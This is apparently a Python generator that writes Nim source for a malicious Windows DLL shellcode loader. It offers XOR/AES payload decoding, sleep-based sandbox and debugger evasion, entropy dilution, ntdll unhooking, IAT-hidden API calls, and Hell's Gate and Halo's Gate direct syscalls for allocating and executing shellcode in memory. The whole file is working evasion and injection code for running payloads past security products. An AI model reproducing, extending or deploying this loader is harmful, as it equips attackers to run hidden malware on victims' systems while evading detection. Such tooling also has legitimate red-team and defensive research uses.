def inject_dll(func_name,iat,xor,aes,bypass,halos_gate,hells_gate,entropy_dilution,unhooking,fiber):
  if xor :
    cypher_line="let shellcode = xor_tab(@shellcode)"
  elif aes :
    cypher_line="let shellcode = decode_shellcode(@shellcode)"
  else:
    cypher_line= ""
  if bypass:
    bypass_line="""let time_to_wait = 4.0
  let start = epochTime()
  sleep(int(time_to_wait * 1000))
  let now = epochTime()
  if now - start < time_to_wait:
    quit(0)
  discard check_debbuging()"""
  else : 
    bypass_line = ""
  
  if entropy_dilution:
    entropy_line= "entropyDilution()"
  else :
    entropy_line =""

  if unhooking:
    unhooking_line= "discard ntdllunhook()"
  else:
    unhooking_line=""


  if not iat and not hells_gate and not halos_gate :
    return"""
proc NimMain() {.cdecl, importc.}

""" + f"""proc {func_name}()""" + """{.stdcall, exportc, dynlib.}"""+f"""=
  {bypass_line}
  {cypher_line}
  {entropy_line}
  {unhooking_line}
  let processId = GetCurrentProcessId()
  echo "Current process ID: ", processId

  # Allouer mémoire
  var allocated: LPVOID = VirtualAlloc(nil, shellcode.len, MEM_COMMIT, PAGE_READWRITE)
  # Copier le shellcode obfusqué
  copyMem(allocated, unsafeAddr shellcode[0], shellcode.len)

  var oldProtect: DWORD

  discard VirtualProtect(allocated , cast[SIZE_T](shellcode.len), 
                          PAGE_EXECUTE_READ, addr oldProtect)

  var threadId: DWORD
  let thread = CreateThread(
    nil,
    0,
    cast[LPTHREAD_START_ROUTINE](allocated),
    nil,
    0,
    addr threadId
  )

  if thread == 0:
    echo "Thread creation failed"
    discard VirtualFree(allocated, 0, MEM_RELEASE)
    return

  echo "Thread created with ID: ", threadId
  discard WaitForSingleObject(thread, INFINITE)
  discard CloseHandle(thread)

  # Nettoyer
  discard VirtualFree(allocated, 0, MEM_RELEASE)

proc DllMain(hinstDLL: HINSTANCE, fdwReason: DWORD, lpvReserved: LPVOID): BOOL"""+""" {.stdcall, exportc, dynlib.} =
  if fdwReason == DLL_PROCESS_ATTACH:
    NimMain()

  return true
  """
  elif iat:
    return """proc NimMain() {.cdecl, importc.}

""" + f"""proc {func_name}()""" + """{.stdcall, exportc, dynlib.}"""+f"""=
  {bypass_line}
  {cypher_line}
  {entropy_line}
  {unhooking_line}

  let kernel32 = LoadLibraryA("kernel32.dll")
  let allocated = iat_VirtualAlloc(kernel32,shellcode.len)

  copyMem(allocated, unsafeAddr shellcode[0], shellcode.len)
  var oldProtect: DWORD

  let iat_protect = iat_VirtualProtect(kernel32,allocated,shellcode.len,PAGE_EXECUTE_READ, addr old_protect)

  if iat_protect == 0 :
    quit(0)

  var threadId: DWORD
  let thread = iat_CreateThread(kernel32,addr threadId,cast[LPTHREAD_START_ROUTINE](allocated))

  if thread == 0:
    echo "thread creation failed"
  discard WaitForSingleObject(thread,INFINITE)
  discard CloseHandle(thread)
  
proc DllMain(hinstDLL: HINSTANCE, fdwReason: DWORD, lpvReserved: LPVOID): BOOL"""+""" {.stdcall, exportc, dynlib.} =
  if fdwReason == DLL_PROCESS_ATTACH:
    NimMain()
  
  return true
"""
  elif hells_gate:
    
    return """proc NimMain() {.cdecl, importc.}

""" + f"""proc {func_name}()""" + """{.stdcall, exportc, dynlib.}"""+f"""=
  {bypass_line}
  {cypher_line}
  {entropy_line}
  {unhooking_line}

  var baseAddress: PVOID = nil
  var size: SIZE_T = shellcode.len
  var oldProtect: ULONG = 0
  var hThread: HANDLE = 0
  
  NtAllocateVirtualMemorySSN = ft_get_syscall_id(\"NtAllocateVirtualMemory\")
  NtProtectVirtualMemorySSN = ft_get_syscall_id(\"NtProtectVirtualMemory\")
  NtCreateThreadExSSN = ft_get_syscall_id(\"NtCreateThreadEx\")
  
  var status = ft_NtAllocateVirtualMemory(
      cast[HANDLE](-1),
      addr baseAddress,
      0,
      addr size,
      MEM_COMMIT or MEM_RESERVE,
      PAGE_EXECUTE_READWRITE)
  
  copyMem(baseAddress, unsafeAddr shellcode[0], shellcode.len)
  
  status = ft_NtProtectVirtualMemory(
      cast[HANDLE](-1),
      addr baseAddress,
      addr size,
      PAGE_EXECUTE_READ,
      addr oldProtect)

  status = ft_NtCreateThreadEx(
      addr hThread,
      0x1FFFFF,
      nil,
      cast[HANDLE](-1),
      cast[pointer](baseAddress),
      nil, 0, 0, 0, 0, nil)
  
  WaitForSingleObject(hThread, INFINITE)
  discard CloseHandle(hThread)

proc DllMain(hinstDLL: HINSTANCE, fdwReason: DWORD, lpvReserved: LPVOID): BOOL"""+""" {.stdcall, exportc, dynlib.} =
  if fdwReason == DLL_PROCESS_ATTACH:
    NimMain()
  
  return true
"""
  elif halos_gate:
    return """proc NimMain() {.cdecl, importc.}

""" + f"""proc {func_name}()""" + """{.stdcall, exportc, dynlib.}"""+f"""=
  {bypass_line}
  {cypher_line}
  {entropy_line}
  {unhooking_line}

  var baseAddress: PVOID = nil
  var size: SIZE_T = shellcode.len
  var oldProtect: ULONG = 0
  var hThread: HANDLE = 0
  
  (NtAllocateVirtualMemorySSN, NtAllocateVirtualMemoryAddress) = ft_halo_gate(\"NtAllocateVirtualMemory\")
  (NtProtectVirtualMemorySSN, NtProtectVirtualMemoryAddress) = ft_halo_gate(\"NtProtectVirtualMemory\")
  (NtCreateThreadExSSN, NtCreateThreadExAddress) = ft_halo_gate(\"NtCreateThreadEx\")
    
  var status = ft_NtAllocateVirtualMemoryHalo(
    cast[HANDLE](-1),
    addr baseAddress,
    0,
    addr size,
    MEM_COMMIT or MEM_RESERVE,
    PAGE_EXECUTE_READWRITE)
  
  copyMem(baseAddress, unsafeAddr shellcode[0], shellcode.len)
  
  status = ft_NtProtectVirtualMemoryHalo(
    cast[HANDLE](-1),
    addr baseAddress,
    addr size,
    PAGE_EXECUTE_READ,
    addr oldProtect)
    
  status = ft_NtCreateThreadExHalo(
    addr hThread,
    0x1FFFFF,
    nil,
    cast[HANDLE](-1),
    cast[pointer](baseAddress),
    nil, 0, 0, 0, 0, nil)
    
  WaitForSingleObject(hThread, INFINITE)
  discard CloseHandle(hThread)

proc DllMain(hinstDLL: HINSTANCE, fdwReason: DWORD, lpvReserved: LPVOID): BOOL"""+""" {.stdcall, exportc, dynlib.} =
  if fdwReason == DLL_PROCESS_ATTACH:
    NimMain()
  
  return true
"""
  elif fiber:
    return """proc NimMain() {.cdecl, importc.}

""" + f"""proc {func_name}()""" + """{.stdcall, exportc, dynlib.}"""+f"""=
  {bypass_line}
  {cypher_line}
  {entropy_line}
  {unhooking_line}

fiber_execute_shellcode(@shellcode)


proc DllMain(hinstDLL: HINSTANCE, fdwReason: DWORD, lpvReserved: LPVOID): BOOL"""+""" {.stdcall, exportc, dynlib.} =
  if fdwReason == DLL_PROCESS_ATTACH:
    NimMain()
  
  return true
"""
